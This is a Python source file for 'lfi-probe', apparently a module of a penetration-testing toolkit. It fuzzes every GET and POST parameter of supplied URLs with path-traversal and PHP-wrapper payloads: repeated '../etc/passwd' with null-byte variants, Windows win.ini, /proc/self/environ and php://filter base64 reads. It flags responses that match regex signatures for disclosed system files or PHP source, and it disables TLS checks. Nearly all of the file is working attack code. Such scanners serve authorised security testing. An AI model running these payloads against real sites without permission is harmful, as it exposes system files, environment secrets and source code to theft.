#!/usr/bin/env python3
"""Generic Local/Remote File Inclusion + path-traversal probe.

Fuzzes every parameter of the given URLs (and POST forms read from stdin as
"url<TAB>body") with target-agnostic traversal and PHP-wrapper payloads, and
flags a parameter when the response reveals contents it should not: a POSIX
passwd line, a Windows .ini section, a /proc leak, or base64 that decodes to PHP
source via php://filter. Nothing here is target-specific — the payloads and the
signatures are the same universal ones a human tester would try on any app.

Usage:
    lfi-probe <url-with-params> [<url> ...]
    printf 'http://h/x\\tp=1&q=2\\n' | lfi-probe       # POST forms on stdin

Auth/UA come from the generic NANOSTRIKE_COOKIE / NANOSTRIKE_USER_AGENT env vars.
"""
import os, sys, base64, urllib.request, urllib.parse, ssl, re

UA = os.environ.get("NANOSTRIKE_USER_AGENT",
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
COOKIE = os.environ.get("NANOSTRIKE_COOKIE", "")

# Universal payloads. {D} expands to increasing traversal depth so we do not
# depend on knowing the app's directory level.
RAW_PAYLOADS = [
    "{D}etc/passwd",
    "{D}etc/passwd%00",
    "....//....//....//....//....//....//etc/passwd",
    "/etc/passwd",
    "{D}Windows/win.ini",
    "{D}windows/win.ini",
    "/proc/self/environ",
    "php://filter/convert.base64-encode/resource=index",
    "php://filter/convert.base64-encode/resource=index.php",
]
DEPTHS = ["../" * n for n in (1, 3, 5, 7, 9, 11)]

SIG_PASSWD = re.compile(r"root:.*?:0:0:", re.S)
SIG_WININI = re.compile(r"\[(fonts|extensions|mail)\]", re.I)
SIG_ENVIRON = re.compile(r"\b(PATH|HTTP_USER_AGENT|DOCUMENT_ROOT)=")
SIG_PHP = re.compile(r"<\?php|<\?=")


def payloads():
    out = []
    for p in RAW_PAYLOADS:
        if "{D}" in p:
            for d in DEPTHS:
                out.append(p.replace("{D}", d))
        else:
            out.append(p)
    return out


def fetch(url, body=None):
    if not str(url).startswith(("http://", "https://")):
        return ""
    req = urllib.request.Request(url, data=(body.encode() if body else None),
                                 headers={"User-Agent": UA})
    if COOKIE:
        req.add_header("Cookie", COOKIE)
    if body:
        req.add_header("Content-Type", "application/x-www-form-urlencoded")
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    try:
        with urllib.request.urlopen(req, timeout=15, context=ctx) as r:
            return r.read().decode("utf-8", "replace")
    except Exception as e:
        try:
            return e.read().decode("utf-8", "replace")  # 4xx/5xx body still useful
        except Exception:
            return ""


def classify(resp, payload):
    if SIG_PASSWD.search(resp):
        return "LFI: /etc/passwd disclosed"
    if SIG_WININI.search(resp):
        return "LFI: Windows win.ini disclosed"
    if "environ" in payload and SIG_ENVIRON.search(resp):
        return "LFI: /proc/self/environ disclosed"
    if payload.startswith("php://filter"):
        # look for a long base64 blob that decodes to PHP source
        for blob in re.findall(r"[A-Za-z0-9+/]{40,}={0,2}", resp):
            try:
                dec = base64.b64decode(blob, validate=False)
                if SIG_PHP.search(dec.decode("utf-8", "replace")):
                    return "LFI: PHP source disclosed via php://filter"
            except Exception:
                pass
    return None


def test_params(method, url, body=None):
    hits = []
    if method == "GET":
        parts = urllib.parse.urlsplit(url)
        q = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
        if not q:
            return hits
        for i, (k, _) in enumerate(q):
            for pl in payloads():
                nq = list(q); nq[i] = (k, pl)
                turl = urllib.parse.urlunsplit(
                    (parts.scheme, parts.netloc, parts.path,
                     urllib.parse.urlencode(nq), parts.fragment))
                verdict = classify(fetch(turl), pl)
                if verdict:
                    hits.append(f"[PROVEN] {verdict} | GET param '{k}' | {turl}")
                    break
    else:  # POST
        fields = urllib.parse.parse_qsl(body, keep_blank_values=True)
        for i, (k, _) in enumerate(fields):
            for pl in payloads():
                nf = list(fields); nf[i] = (k, pl)
                nb = urllib.parse.urlencode(nf)
                verdict = classify(fetch(url, nb), pl)
                if verdict:
                    hits.append(f"[PROVEN] {verdict} | POST param '{k}' | {url} ({nb})")
                    break
    return hits


def main():
    targets = [("GET", u, None) for u in sys.argv[1:]]
    if not sys.stdin.isatty():
        for line in sys.stdin:
            line = line.rstrip("\n")
            if "\t" in line:
                u, b = line.split("\t", 1)
                targets.append(("POST", u, b))
    found = []
    for method, url, body in targets:
        found += test_params(method, url, body)
    if found:
        print("\n".join(found))
        print(f"\n[lfi-probe] {len(found)} file-inclusion point(s) confirmed")
    else:
        print("[lfi-probe] no file-inclusion found on the given parameters")


if __name__ == "__main__":
    main()
